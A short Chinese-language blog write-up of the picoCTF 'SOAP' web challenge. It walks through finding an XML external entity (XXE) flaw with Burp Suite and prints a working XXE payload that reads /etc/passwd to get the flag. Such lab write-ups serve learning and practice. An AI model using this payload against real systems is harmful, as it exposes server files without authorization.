---
title: "SOAP"
description: "Writeup for the SOAP challenge from picoCTF."
pubDate: 2025-07-11T08:00:00+08:00
parentPost: "picoctf"
isDraft: false
tags: ["picoCTF", "Web"]
category: "Practice"
---

題目說要讀 `/etc/passwd`

![index](../../../assets/images/blog/picoCTF/SOAP/image-3.png)

按下 `Detail` 可以發現下方會跑出文字，是透過送出不同的 id 改變得到的內容，但如果改成除了 1、2、3 以外的 id 就會顯示 invaild

![form](../../../assets/images/blog/picoCTF/SOAP/image.png)

有點沒有頭緒看了一下提示，提示是 `XML external entity Injection`

開 `Burp Suite` 觀察一下就會發現這是提示說的 XML 格式，並且允許定義 DOCTYPE 和 External Entity

![Burp Suite](../../../assets/images/blog/picoCTF/SOAP/image-1.png)

把原本送出的 id 改掉

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE data [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<data>
  <ID>&xxe;</ID>
</data>
```

成功讀取 `/etc/passwd` 並得到 flag

![flag](../../../assets/images/blog/picoCTF/SOAP/image-2.png)
